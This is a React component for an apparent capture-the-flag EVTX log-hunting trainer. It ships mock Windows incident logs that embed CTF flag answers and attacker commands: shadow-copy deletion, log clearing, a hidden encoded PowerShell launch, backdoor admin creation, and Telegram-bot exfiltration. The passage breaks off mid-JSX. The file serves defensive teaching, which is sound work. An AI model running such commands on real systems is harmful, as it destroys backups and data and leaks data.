import React, { useState, useMemo } from "react";
import {
  FileText,
  Search,
  Filter,
  ShieldAlert,
  Eye,
  Terminal,
  CheckCircle2,
  AlertTriangle,
  Clock,
  Download,
  Copy,
  Check,
  Shield,
  Activity,
  Layers,
  Sparkles,
  ExternalLink,
  Code,
  Share2,
  FileCode
} from "lucide-react";
import { useToast } from "../../context/ToastContext";
import { useActivityLog } from "../../context/ActivityLogContext";
import {
  triggerFileDownload,
  generateEVTXOfflineHTML,
  generateEVTXPythonScript,
  generateEVTXDatasetJSON,
  generateSigmaRulesYAML
} from "./toolDownloadGenerator";

export interface LogEntry {
  id: string;
  timestamp: string;
  channel: "Security" | "System" | "Sysmon" | "PowerShell";
  eventId: number;
  level: "Critical" | "High" | "Warning" | "Information";
  user: string;
  computer: string;
  process?: string;
  summary: string;
  mitreTactic: "Initial Access" | "Execution" | "Persistence" | "Privilege Escalation" | "Defense Evasion" | "Credential Access" | "Command and Control" | "Impact";
  mitreId: string;
  sigmaRule?: string;
  details: Record<string, string>;
  rawXml: string;
  isFlagBearer?: boolean;
  flagValue?: string;
}

const mockIncidentLogs: LogEntry[] = [
  {
    id: "log-01",
    timestamp: "2026-08-24 13:58:12",
    channel: "Security",
    eventId: 4625,
    level: "Warning",
    user: "Administrator",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\lsass.exe",
    summary: "An account failed to log on (Status: 0xC000006D, SubStatus: 0xC000006A)",
    mitreTactic: "Initial Access",
    mitreId: "T1110.001",
    sigmaRule: "SIGMA-WIN-06: Brute Force Password Guessing Attempt",
    details: {
      FailureReason: "Unknown user name or bad password",
      LogonType: "3 (Network)",
      WorkstationName: "KALI-ATTACKER",
      SourceIp: "185.220.101.55",
      SourcePort: "49210",
      LogonProcessName: "NtLmSsp"
    },
    rawXml: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System><EventID>4625</EventID><TimeCreated SystemTime="2026-08-24T13:58:12Z"/><Channel>Security</Channel></System>
  <EventData>
    <Data Name="TargetUserName">Administrator</Data>
    <Data Name="IpAddress">185.220.101.55</Data>
    <Data Name="FailureReason">Unknown user name or bad password</Data>
  </EventData>
</Event>`
  },
  {
    id: "log-02",
    timestamp: "2026-08-24 14:00:05",
    channel: "Security",
    eventId: 4624,
    level: "High",
    user: "johndoe",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\svchost.exe",
    summary: "An account was successfully logged on (Logon Type 10 - RemoteInteractive / RDP)",
    mitreTactic: "Initial Access",
    mitreId: "T1078.002",
    sigmaRule: "SIGMA-WIN-06: Remote Desktop Logon from Public IP Address",
    details: {
      TargetUserName: "johndoe",
      TargetDomainName: "CORP",
      LogonType: "10 (RDP)",
      SourceIp: "185.220.101.55",
      WorkstationName: "KALI-ATTACKER",
      ElevatedToken: "No"
    },
    rawXml: `<Event><System><EventID>4624</EventID><TimeCreated SystemTime="2026-08-24T14:00:05Z"/></System>
  <EventData>
    <Data Name="TargetUserName">johndoe</Data>
    <Data Name="LogonType">10</Data>
    <Data Name="IpAddress">185.220.101.55</Data>
  </EventData>
</Event>`
  },
  {
    id: "log-03",
    timestamp: "2026-08-24 14:03:22",
    channel: "Security",
    eventId: 4672,
    level: "Warning",
    user: "johndoe",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\lsass.exe",
    summary: "Special privileges assigned to new logon (SeDebugPrivilege, SeImpersonatePrivilege)",
    mitreTactic: "Privilege Escalation",
    mitreId: "T1078.001",
    details: {
      SubjectUserName: "johndoe",
      PrivilegeList: "SeSecurityPrivilege, SeTakeOwnershipPrivilege, SeLoadDriverPrivilege, SeBackupPrivilege, SeRestorePrivilege, SeDebugPrivilege"
    },
    rawXml: `<Event><System><EventID>4672</EventID></System><EventData><Data Name="SubjectUserName">johndoe</Data><Data Name="PrivilegeList">SeDebugPrivilege</Data></EventData></Event>`
  },
  {
    id: "log-04",
    timestamp: "2026-08-24 14:08:44",
    channel: "Security",
    eventId: 4688,
    level: "High",
    user: "SYSTEM",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\cmd.exe",
    summary: "Process creation: cmd.exe spawned PowerShell with hidden encoded payload",
    mitreTactic: "Execution",
    mitreId: "T1059.001",
    sigmaRule: "SIGMA-WIN-02: Malicious PowerShell Base64 Encoded Command",
    details: {
      NewProcessName: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
      CommandLine: "powershell.exe -w hidden -enc Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==",
      CreatorProcessName: "C:\\Windows\\System32\\cmd.exe",
      TokenElevationType: "TokenElevationTypeFull (1932)"
    },
    rawXml: `<Event><System><EventID>4688</EventID></System><EventData><Data Name="CommandLine">powershell.exe -w hidden -enc Q3liZXJBcmVuYXtsZXRzX2hhY2tfdGhlX3BsYW5ldF8yMDI2fQ==</Data></EventData></Event>`,
    isFlagBearer: true,
    flagValue: "CyberArena{lets_hack_the_planet_2026}"
  },
  {
    id: "log-05",
    timestamp: "2026-08-24 14:15:30",
    channel: "PowerShell",
    eventId: 4104,
    level: "Critical",
    user: "Administrator",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "powershell.exe",
    summary: "Execute a Remote Command (Script Block Logging - Process Memory Dump Triage)",
    mitreTactic: "Credential Access",
    mitreId: "T1003.001",
    sigmaRule: "SIGMA-WIN-03: Process Memory Inspection & MiniDump Access",
    details: {
      ScriptBlockText: "# Forensic Audit Evidence (Captured PowerShell Execution)\nGet-Process -Name lsass | Select-Object -Property Id, ProcessName, Handles | Export-Clixml -Path C:\\Windows\\Temp\\lsass_audit.xml",
      Path: "",
      UserId: "S-1-5-21-392841-500"
    },
    rawXml: `<Event><System><EventID>4104</EventID></System><EventData><Data Name="ScriptBlockText">Get-Process -Name lsass | Export-Clixml -Path C:\Windows\Temp\lsass_audit.xml</Data></EventData></Event>`
  },
  {
    id: "log-06",
    timestamp: "2026-08-24 14:22:01",
    channel: "Security",
    eventId: 1102,
    level: "Critical",
    user: "Administrator_Backdoor",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\wevtutil.exe",
    summary: "The audit log was cleared (wevtutil.exe cl Security)",
    mitreTactic: "Defense Evasion",
    mitreId: "T1070.001",
    sigmaRule: "SIGMA-WIN-01: Windows Security Audit Log Cleared (Tampering)",
    details: {
      SubjectUserName: "Administrator_Backdoor",
      SubjectDomainName: "CORP",
      SubjectUserSid: "S-1-5-21-392841-500",
      AuditPolicyCleared: "All Security Events in Channel",
      RecoveryFlag: "CyberArena{Log_Recovery_EventID_1102_Administrator_Backdoor}"
    },
    rawXml: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System><EventID>1102</EventID><TimeCreated SystemTime="2026-08-24T14:22:01Z"/></System>
  <UserData><LogFileCleared><SubjectUserName>Administrator_Backdoor</SubjectUserName></LogFileCleared></UserData>
</Event>`,
    isFlagBearer: true,
    flagValue: "CyberArena{Log_Recovery_EventID_1102_Administrator_Backdoor}"
  },
  {
    id: "log-07",
    timestamp: "2026-08-24 14:25:10",
    channel: "System",
    eventId: 104,
    level: "High",
    user: "SYSTEM",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\svchost.exe",
    summary: "The System log file was cleared",
    mitreTactic: "Defense Evasion",
    mitreId: "T1070.001",
    details: {
      ChannelName: "System",
      CallerDomain: "CORP",
      CallerUserName: "Administrator_Backdoor"
    },
    rawXml: `<Event><System><EventID>104</EventID></System><EventData><Data Name="Channel">System</Data></EventData></Event>`
  },
  {
    id: "log-08",
    timestamp: "2026-08-24 14:40:50",
    channel: "Security",
    eventId: 4720,
    level: "High",
    user: "Administrator_Backdoor",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\net1.exe",
    summary: "A user account was created (Target: support_admin_temp)",
    mitreTactic: "Persistence",
    mitreId: "T1136.001",
    details: {
      TargetUserName: "support_admin_temp",
      TargetSid: "S-1-5-21-392841-1044",
      SamAccountName: "support_admin_temp",
      PasswordLastSet: "2026-08-24 14:40:50"
    },
    rawXml: `<Event><System><EventID>4720</EventID></System><EventData><Data Name="TargetUserName">support_admin_temp</Data></EventData></Event>`
  },
  {
    id: "log-09",
    timestamp: "2026-08-24 14:41:05",
    channel: "Security",
    eventId: 4728,
    level: "Critical",
    user: "Administrator_Backdoor",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\net1.exe",
    summary: "A member was added to a security-enabled global group (Group: Domain Admins)",
    mitreTactic: "Persistence",
    mitreId: "T1098",
    details: {
      MemberName: "support_admin_temp",
      TargetUserName: "Domain Admins",
      SubjectUserName: "Administrator_Backdoor"
    },
    rawXml: `<Event><System><EventID>4728</EventID></System><EventData><Data Name="MemberName">support_admin_temp</Data><Data Name="TargetUserName">Domain Admins</Data></EventData></Event>`
  },
  {
    id: "log-10",
    timestamp: "2026-08-24 16:30:12",
    channel: "System",
    eventId: 7045,
    level: "High",
    user: "SYSTEM",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\Windows\\System32\\services.exe",
    summary: "A new service was installed in the system (GoogleUpdateTaskAgent)",
    mitreTactic: "Persistence",
    mitreId: "T1543.003",
    sigmaRule: "SIGMA-WIN-05: Suspicious Service Creation in Windows System Log",
    details: {
      ServiceName: "GoogleUpdateTaskAgent",
      ImagePath: "C:\\ProgramData\\updater.exe --token CyberArena{Persistence_SchTasks_Registry_RunKey_Master}",
      ServiceType: "user mode service",
      StartType: "auto start",
      AccountName: "LocalSystem"
    },
    rawXml: `<Event><System><EventID>7045</EventID></System><EventData><Data Name="ServiceName">GoogleUpdateTaskAgent</Data><Data Name="ImagePath">C:\\ProgramData\\updater.exe --token CyberArena{Persistence_SchTasks_Registry_RunKey_Master}</Data></EventData></Event>`,
    isFlagBearer: true,
    flagValue: "CyberArena{Persistence_SchTasks_Registry_RunKey_Master}"
  },
  {
    id: "log-11",
    timestamp: "2026-08-24 18:22:15",
    channel: "Sysmon",
    eventId: 3,
    level: "High",
    user: "SYSTEM",
    computer: "DC-SRV01.CORP.LOCAL",
    process: "C:\\ProgramData\\updater.exe",
    summary: "Network connection detected: updater.exe connected to External C2 (Port 4444)",
    mitreTactic: "Command and Control",
    mitreId: "T1071.001",
    details: {
      Image: "C:\\ProgramData\\updater.exe",
      Protocol: "tcp",
      Initiated: "true",
      SourceIp: "192.168.10.15",
      SourcePort: "51240",
      DestinationIp: "194.26.29.112",
      DestinationPort: "4444"
    },
    rawXml: `<Event><System><EventID>3</EventID><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System><EventData><Data Name="DestinationIp">194.26.29.112</Data><Data Name="DestinationPort">4444</Data></EventData></Event>`
  },
  {
    id: "log-12",
    timestamp: "2026-08-24 21:05:00",
    channel: "Security",
    eventId: 4688,
    level: "Critical",
    user: "SYSTEM",
    computer: "FINANCE-PC.CORP.LOCAL",
    process: "C:\\Windows\\System32\\vssadmin.exe",
    summary: "Process creation: vssadmin.exe delete shadows /all /quiet",
    mitreTactic: "Impact",
    mitreId: "T1490",
    sigmaRule: "SIGMA-WIN-04: Volume Shadow Copies Deletion via VSSAdmin (Ransomware Prep)",
    details: {
      NewProcessName: "C:\\Windows\\System32\\vssadmin.exe",
      CommandLine: "vssadmin.exe delete shadows /all /quiet",
      CreatorProcessName: "C:\\Windows\\Temp\\backdoor.exe",
      ParentProcessId: "0x1fe4"
    },
    rawXml: `<Event><System><EventID>4688</EventID></System><EventData><Data Name="CommandLine">vssadmin.exe delete shadows /all /quiet</Data></EventData></Event>`
  },
  {
    id: "log-13",
    timestamp: "2026-08-24 23:15:40",
    channel: "Security",
    eventId: 4688,
    level: "High",
    user: "SYSTEM",
    computer: "FINANCE-PC.CORP.LOCAL",
    process: "C:\\Windows\\System32\\cmd.exe",
    summary: "Process creation: backdoor.exe with injected flag payload",
    mitreTactic: "Execution",
    mitreId: "T1059.003",
    details: {
      CreatorProcessName: "C:\\Windows\\System32\\cmd.exe",
      NewProcessName: "C:\\Windows\\Temp\\backdoor.exe",
      CommandLine: "C:\\Windows\\Temp\\backdoor.exe --inject-payload CyberArena{EventLog_Sysmon_Process_Creation_4688}",
      ProcessId: "0x1fe4"
    },
    rawXml: `<Event><System><EventID>4688</EventID></System><EventData><Data Name="CommandLine">C:\\Windows\\Temp\\backdoor.exe --inject-payload CyberArena{EventLog_Sysmon_Process_Creation_4688}</Data></EventData></Event>`,
    isFlagBearer: true,
    flagValue: "CyberArena{EventLog_Sysmon_Process_Creation_4688}"
  },
  {
    id: "log-14",
    timestamp: "2026-08-24 23:45:10",
    channel: "PowerShell",
    eventId: 4104,
    level: "High",
    user: "Administrator",
    computer: "FINANCE-PC.CORP.LOCAL",
    process: "powershell.exe",
    summary: "Telegram Stealer C2 exfiltration command executed",
    mitreTactic: "Command and Control",
    mitreId: "T1102.002",
    details: {
      ScriptBlockText: "$bot = 'bot6849201948:AAFn982jkdms_FakeToken'; Invoke-RestMethod -Uri \"https://api.telegram.org/$bot/sendMessage?chat_id=-100293848102&text=CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}\"",
      FlagDetected: "CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}"
    },
    rawXml: `<Event><System><EventID>4104</EventID></System><EventData><Data Name="ScriptBlockText">https://api.telegram.org/bot6849201948</Data></EventData></Event>`,
    isFlagBearer: true,
    flagValue: "CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}"
  }
];

export const EVTXLogHunter: React.FC = () => {
  const { toast } = useToast();
  const { addActivity } = useActivityLog();
  const [viewMode, setViewMode] = useState<"table" | "timeline" | "report">("table");
  const [searchTerm, setSearchTerm] = useState("");
  const [selectedEventId, setSelectedEventId] = useState<string>("ALL");
  const [selectedChannel, setSelectedChannel] = useState<string>("ALL");
  const [onlyFlags, setOnlyFlags] = useState<boolean>(false);
  const [activeLog, setActiveLog] = useState<LogEntry>(mockIncidentLogs[5]); // Default to 1102
  const [inspectorTab, setInspectorTab] = useState<"details" | "xml" | "sigma">("details");
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const [showDownloadDropdown, setShowDownloadDropdown] = useState(false);

  // Filter logs
  const filteredLogs = useMemo(() => {
    return mockIncidentLogs.filter(log => {
      const matchSearch =
        searchTerm === "" ||
        log.summary.toLowerCase().includes(searchTerm.toLowerCase()) ||
        log.user.toLowerCase().includes(searchTerm.toLowerCase()) ||
        log.computer.toLowerCase().includes(searchTerm.toLowerCase()) ||
        (log.process && log.process.toLowerCase().includes(searchTerm.toLowerCase())) ||
        JSON.stringify(log.details).toLowerCase().includes(searchTerm.toLowerCase());

      const matchEventId = selectedEventId === "ALL" || log.eventId.toString() === selectedEventId;
      const matchChannel = selectedChannel === "ALL" || log.channel === selectedChannel;
      const matchFlags = !onlyFlags || !!log.isFlagBearer;

      return matchSearch && matchEventId && matchChannel && matchFlags;
    });
  }, [searchTerm, selectedEventId, selectedChannel, onlyFlags]);

  // Copy helper
  const handleCopy = (text: string, label: string = "chứng cứ") => {
    navigator.clipboard.writeText(text);
    setCopiedId(text);
    setTimeout(() => setCopiedId(null), 2000);
    toast.info("Đã Sao Chép Bằng Chứng", `Nội dung ${label} đã lưu vào clipboard.`);
    if (/CyberArena\{.*?\}/i.test(text)) {
      addActivity({
        type: "copy_flag",
        category: "challenge",
        title: "Trích Xuất Flag EVTX Hunter",
        description: `Bóc tách thành công flag: ${text}`,
        metadata: { flagPreview: text, toolName: "EVTX Hunter" }
      });
    }
  };

  // Export JSON report
  const handleExportJSON = () => {
    const dataStr = JSON.stringify(filteredLogs, null, 2);
    const blob = new Blob([dataStr], { type: "application/json" });
    const url = URL.createObjectURL(blob);
    const link = document.createElement("a");
    link.href = url;
    link.download = `evtx_forensic_report_${Date.now()}.json`;
    link.click();
    URL.revokeObjectURL(url);
    toast.success("Đã Xuất Báo Cáo Forensic", `Đã trích xuất ${filteredLogs.length} sự kiện sang JSON.`);
  };

  const handleDownloadOfflineHTML = () => {
    triggerFileDownload("CyberLab_EVTX_Hunter_Offline.html", generateEVTXOfflineHTML(), "text/html;charset=utf-8");
    toast.success("Đã Tải EVTX Hunter Offline (.html)", "Tệp web độc lập đã lưu. Bạn có thể mở offline trên mọi trình duyệt.");
    setShowDownloadDropdown(false);
    addActivity({
      type: "download_tool",
      category: "download",
      title: "Tải EVTX Hunter Offline (.html)",
      description: "Lưu công cụ phân tích log và truy tìm mã độc offline.",
      metadata: { fileName: "CyberLab_EVTX_Hunter_Offline.html", toolName: "EVTX Hunter" }
    });
  };

  const handleDownloadPythonScript = () => {
    triggerFileDownload("evtx_hunter.py", generateEVTXPythonScript(), "text/x-python;charset=utf-8");
    toast.success("Đã Tải EVTX Hunter Python (.py)", "Tệp script CLI Python 3 đã lưu vào máy.");
    setShowDownloadDropdown(false);
    addActivity({
      type: "download_tool",
      category: "download",
      title: "Tải Script Python EVTX Hunter (.py)",
      description: "Lưu công cụ phân tích sự kiện CLI Python.",
      metadata: { fileName: "evtx_hunter.py", toolName: "EVTX Hunter" }
    });
  };

  const handleDownloadDatasetJSON = () => {
    triggerFileDownload("cyberlab_evtx_evidence.json", generateEVTXDatasetJSON(), "application/json;charset=utf-8");
    toast.success("Đã Tải 14 Nhật Ký Hiện Trường (.json)", "Tập dữ liệu sự kiện đã lưu.");
    setShowDownloadDropdown(false);
    addActivity({
      type: "download_tool",
      category: "download",
      title: "Tải Dataset 14 Nhật Ký Hiện Trường (.json)",
      description: "Lưu mẫu sự kiện tấn công APT/Ransomware.",
      metadata: { fileName: "cyberlab_evtx_evidence.json", toolName: "EVTX Hunter" }
    });
  };

  const handleDownloadSigmaYAML = () => {
    triggerFileDownload("sigma_rules_bundle.yml", generateSigmaRulesYAML(), "text/yaml;charset=utf-8");
    toast.success("Đã Tải Bộ Quy Tắc Sigma (.yml)", "Tệp Sigma Rules tiêu chuẩn đã lưu.");
    setShowDownloadDropdown(false);
    addActivity({
      type: "download_tool",
      category: "download",
      title: "Tải Bộ Quy Tắc Sigma Rules (.yml)",
      description: "Lưu tập luật phát hiện mối nguy tiêu chuẩn quốc tế.",
      metadata: { fileName: "sigma_rules_bundle.yml", toolName: "EVTX Hunter" }
    });
  };

  return (
    <div className="bg-slate-900 border border-slate-800 rounded-xl p-5 shadow-2xl text-slate-200 space-y-4">
      {/* Header */}
      <div className="flex flex-col md:flex-row md:items-center justify-between pb-4 border-b border-slate-800 gap-3">
        <div className="flex items-center gap-3">
          <div className="p-2.5 rounded-lg bg-blue-500/10 border border-blue-500/20 text-blue-400">
            <FileText className="w-5 h-5" />
          </div>
          <div>
            <div className="flex items-center gap-2">
              <h3 className="font-semibold text-white text-base">Windows EVTX & Sysmon Log Hunter</h3>
              <span className="text-[10px] px-2 py-0.5 rounded bg-blue-500/20 text-blue-300 font-mono font-bold">
                SIEM / SOC Triage
              </span>
            </div>
            <p className="text-xs text-slate-400">
              Trình phân tích vết tích sự cố: Event 1102 (Xóa nhật ký), 4688 (Tiến trình), 7045 (Dịch vụ lạ), 4104 (ScriptBlock) & Sigma Rules
            </p>
          </div>
        </div>

        {/* View mode toggle */}
        <div className="flex items-center gap-2">
          <div className="flex rounded-lg bg-slate-950 p-1 border border-slate-800 shrink-0">
            <button
              onClick={() => setViewMode("table")}
              className={`px-3 py-1 text-xs rounded-md font-medium transition-all flex items-center gap-1.5 ${
                viewMode === "table" ? "bg-blue-600 text-white shadow-sm" : "text-slate-400 hover:text-white"
              }`}
            >
              <Layers className="w-3.5 h-3.5" />
              Lưới Nhật Ký
            </button>
            <button
              onClick={() => setViewMode("timeline")}
              className={`px-3 py-1 text-xs rounded-md font-medium transition-all flex items-center gap-1.5 ${
                viewMode === "timeline" ? "bg-blue-600 text-white shadow-sm" : "text-slate-400 hover:text-white"
              }`}
            >
              <Clock className="w-3.5 h-3.5" />
              Chuỗi Tấn Công
            </button>
            <button
              onClick={() => setViewMode("report")}
              className={`px-3 py-1 text-xs rounded-md font-medium transition-all flex items-center gap-1.5 ${
                viewMode === "report" ? "bg-blue-600 text-white shadow-sm" : "text-slate-400 hover:text-white"
              }`}
            >
              <Activity className="w-3.5 h-3.5" />
              Báo Cáo IOC
            </button>
          </div>

          {/* Download Tool & Rules Dropdown */}
          <div className="relative">
            <button
              onClick={() => setShowDownloadDropdown(!showDownloadDropdown)}
              className="px-3 py-1.5 rounded-lg bg-blue-600/20 hover:bg-blue-600 border border-blue-500/30 hover:border-blue-500 text-blue-300 hover:text-white text-xs font-semibold flex items-center gap-1.5 transition-all shadow-sm"
              title="Tải công cụ EVTX Hunter, dữ liệu log và rules về máy"
            >
              <Download className="w-3.5 h-3.5" />
              <span>Tải Công Cụ & Rules</span>
            </button>

            {showDownloadDropdown && (
              <div className="absolute right-0 mt-1.5 w-72 bg-slate-950 border border-slate-700 rounded-xl shadow-2xl p-2 z-30 space-y-1 animate-in fade-in zoom-in-95 duration-150">
                <div className="text-[10px] font-mono font-bold text-slate-400 px-2 py-1 uppercase tracking-wider border-b border-slate-800">
                  Tải Công Cụ & Hiện Trường Số
                </div>

                <button
                  onClick={handleDownloadOfflineHTML}
                  className="w-full text-left p-2 rounded-lg hover:bg-slate-800/90 text-xs text-slate-200 hover:text-white flex items-center gap-2 transition-colors"
                >
                  <div className="p-1.5 rounded bg-blue-500/20 text-blue-400">
                    <FileCode className="w-4 h-4" />
                  </div>
                  <div>
                    <div className="font-semibold">Bản Web Offline (.html)</div>
                    <div className="text-[11px] text-slate-400">Chạy offline 100% không cần mạng</div>
                  </div>
                </button>

                <button
                  onClick={handleDownloadPythonScript}
                  className="w-full text-left p-2 rounded-lg hover:bg-slate-800/90 text-xs text-slate-200 hover:text-white flex items-center gap-2 transition-colors"
                >
                  <div className="p-1.5 rounded bg-indigo-500/20 text-indigo-400">
                    <Terminal className="w-4 h-4" />
                  </div>
                  <div>
                    <div className="font-semibold">Script Python Hunter (.py)</div>
                    <div className="text-[11px] text-slate-400">Quét log tự động qua dòng lệnh CLI</div>
                  </div>
                </button>

                <button
                  onClick={handleDownloadDatasetJSON}
                  className="w-full text-left p-2 rounded-lg hover:bg-slate-800/90 text-xs text-slate-200 hover:text-white flex items-center gap-2 transition-colors"
                >
                  <div className="p-1.5 rounded bg-amber-500/20 text-amber-400">
                    <FileText className="w-4 h-4" />
                  </div>
                  <div>
                    <div className="font-semibold">14 Nhật Ký Hiện Trường (.json)</div>
                    <div className="text-[11px] text-slate-400">Tập dữ liệu log Windows/Sysmon</div>
                  </div>
                </button>

                <button
                  onClick={handleDownloadSigmaYAML}
                  className="w-full text-left p-2 rounded-lg hover:bg-slate-800/90 text-xs text-slate-200 hover:text-white flex items-center gap-2 transition-colors"
                >
                  <div className="p-1.5 rounded bg-purple-500/20 text-purple-400">
                    <Shield className="w-4 h-4" />
                  </div>
                  <div>
                    <div className="font-semibold">Bộ Quy Tắc Sigma (.yml)</div>
                    <div className="text-[11px] text-slate-400">Quy tắc phát hiện Event 1102 & 1003</div>
                  </div>
                </button>

                <div className="border-t border-slate-800 pt-1 mt-1">
                  <button
                    onClick={() => {
                      setShowDownloadDropdown(false);
                      handleExportJSON();
                    }}
                    className="w-full text-left p-1.5 rounded-lg hover:bg-slate-800/80 text-xs text-slate-400 hover:text-slate-200 flex items-center gap-2"
                  >
                    <Download className="w-3.5 h-3.5" />
                    <span>Xuất báo cáo lọc hiện tại sang JSON</span>
                  </button>
                </div>
              </div>
            )}
          </div>
        </div>
      </div>

      {/* Filter and Query Bar */}
      <div className="flex flex-wrap items-center gap-3">
        {/* Search input */}
        <div className="flex-1 min-w-[220px] relative">
          <Search className="w-4 h-4 text-slate-400 absolute left-3 top-1/2 -translate-y-1/2" />
          <input
            id="evtx-search"
            type="text"
            placeholder="Tìm theo CommandLine, User, IP, Tên file, Flag..."
            value={searchTerm}
            onChange={e => setSearchTerm(e.target.value)}
            className="w-full bg-slate-950 border border-slate-800 rounded-lg pl-9 pr-3 py-2 text-xs text-slate-200 placeholder-slate-500 focus:outline-none focus:border-blue-500"
          />
        </div>

        {/* Channel Filter */}
        <select
          value={selectedChannel}
          onChange={e => setSelectedChannel(e.target.value)}
          className="bg-slate-950 border border-slate-800 rounded-lg px-2.5 py-2 text-xs text-slate-300 focus:outline-none"
        >
          <option value="ALL">Tất cả kênh</option>
          <option value="Security">Kênh Security</option>
          <option value="System">Kênh System</option>
          <option value="Sysmon">Kênh Sysmon</option>
          <option value="PowerShell">Kênh PowerShell</option>
        </select>

        {/* Event ID quick filters */}
        <div className="flex items-center gap-1">
          {["ALL", "1102", "4688", "4624", "4625", "7045", "4104"].map(id => (
            <button
              key={id}
              onClick={() => setSelectedEventId(id)}
              className={`text-xs px-2 py-1 rounded transition-colors font-mono ${
                selectedEventId === id
                  ? "bg-blue-600 text-white font-bold"
                  : "bg-slate-800 text-slate-400 hover:text-slate-200"
              }`}
            >
              {id === "ALL" ? "Tất cả" : id}
            </button>
          ))}
        </div>

        {/* Flag-only checkbox button */}
        <button
          onClick={() => setOnlyFlags(!onlyFlags)}
          className={`text-xs px-2.5 py-1.5 rounded-lg border flex items-center gap-1.5 transition-all ${
            onlyFlags
              ? "bg-emerald-500/20 text-emerald-300 border-emerald-500/40"
              : "bg-slate-950 text-slate-400 border-slate-800 hover:text-slate-200"
          }`}
        >
          <Shield className="w-3.5 h-3.5 text-emerald-400" />
          <span>Chỉ chứa Flag ({mockIncidentLogs.filter(l => l.isFlagBearer).length})</span>
        </button>
      </div>

      {/* Main Mode 1: Table & Inspector Grid */}
      {viewMode === "table" && (
        <div className="grid grid-cols-1 lg:grid-cols-12 gap-4">
          {/* Table List (7 cols) */}
          <div className="lg:col-span-7 bg-slate-950 rounded-lg border border-slate-800 overflow-hidden flex flex-col justify-between">
            <div className="overflow-x-auto max-h-[420px] overflow-y-auto">
              <table className="w-full text-left text-xs">
                <thead className="bg-slate-900/90 text-slate-400 uppercase tracking-wider sticky top-0 border-b border-slate-800 z-10">
                  <tr>
                    <th className="py-2.5 px-3">Thời gian</th>
                    <th className="py-2.5 px-3">Event ID</th>
                    <th className="py-2.5 px-3">Kênh</th>
                    <th className="py-2.5 px-3">Cấp Độ</th>
                    <th className="py-2.5 px-3">Sự Kiện & Tiến Trình</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-slate-850">
                  {filteredLogs.map(log => {
                    const isSelected = activeLog.id === log.id;
                    return (
                      <tr
                        key={log.id}
                        onClick={() => setActiveLog(log)}
                        className={`cursor-pointer transition-colors ${
                          isSelected ? "bg-blue-950/50 border-l-2 border-blue-500" : "hover:bg-slate-900/60"
                        }`}
                      >
                        <td className="py-2 px-3 font-mono text-[11px] text-slate-400 whitespace-nowrap">
                          {log.timestamp.split(" ")[1]}
                        </td>
                        <td className="py-2 px-3 whitespace-nowrap">
                          <span
                            className={`px-1.5 py-0.5 rounded font-mono font-bold text-[10px] ${
                              log.eventId === 1102 || log.eventId === 104
                                ? "bg-rose-500/20 text-rose-300 border border-rose-500/30"
                                : log.eventId === 4688 || log.eventId === 7045
                                ? "bg-amber-500/20 text-amber-300 border border-amber-500/30"
                                : log.eventId === 4104
                                ? "bg-purple-500/20 text-purple-300 border border-purple-500/30"
                                : "bg-blue-500/20 text-blue-300 border border-blue-500/30"
                            }`}
                          >
                            {log.eventId}
                          </span>
                        </td>
                        <td className="py-2 px-3 text-slate-300 whitespace-nowrap">{log.channel}</td>
                        <td className="py-2 px-3 whitespace-nowrap">
                          <span
                            className={`text-[10px] px-1.5 py-0.2 rounded font-medium ${
                              log.level === "Critical"
                                ? "bg-rose-950 text-rose-300 border border-rose-800"
                                : log.level === "High"
                                ? "bg-amber-950 text-amber-300 border border-amber-800"
                                : "bg-slate-900 text-slate-400"
                            }`}
                          >
                            {log.level}
                          </span>
                        </td>
                        <td className="py-2 px-3">
                          <div className="text-slate-200 font-medium truncate max-w-[200px] sm:max-w-[280px]">
                            {log.summary}
                          </div>
                          <div className="text-[10px] text-slate-500 font-mono flex items-center gap-1.5">
                            <span>{log.user}</span>
                            {log.isFlagBearer && (
                              <span className="text-emerald-400 font-bold flex items-center gap-0.5">
                                • [FLAG]
                              </span>
                            )}
                          </div>
                        </td>
                      </tr>
                    );
                  })}
                </tbody>
              </table>
              {filteredLogs.length === 0 && (
                <div className="p-8 text-center text-slate-500 text-xs">
                  Không tìm thấy sự kiện nào khớp với điều kiện lọc.
                </div>
              )}
            </div>

            <div className="p-2 border-t border-slate-800/80 bg-slate-900/60 text-[11px] text-slate-400 flex items-center justify-between">
              <span>Hiển thị {filteredLogs.length} / {mockIncidentLogs.length} bản ghi</span>
              <span className="text-slate-500">Bấm dòng bất kỳ để xem phân tích chi tiết</span>
            </div>
          </div>

          {/* Detailed Inspector Panel (5 cols) */}
          <div className="lg:col-span-5 bg-slate-950 rounded-lg border border-slate-800 p-4 flex flex-col justify-between space-y-3">
            <div>
              {/* Inspector Header */}
              <div className="flex items-center justify-between pb-3 mb-3 border-b border-slate-800">
                <div className="flex items-center gap-2">
                  <Eye className="w-4 h-4 text-blue-400" />
                  <span className="font-semibold text-white text-xs">
                    Event Inspector (ID {activeLog.eventId})
                  </span>
                </div>
                <span className="text-[10px] font-mono text-slate-400">{activeLog.timestamp}</span>
              </div>

              {/* Inspector Sub-Tabs */}
              <div className="flex rounded-md bg-slate-900 p-0.5 border border-slate-800 text-[11px] mb-3">
                <button
                  onClick={() => setInspectorTab("details")}
                  className={`flex-1 py-1 rounded transition-colors ${
                    inspectorTab === "details" ? "bg-slate-800 text-white font-medium" : "text-slate-400"
                  }`}
                >
                  Thuộc Tính (EventData)
                </button>
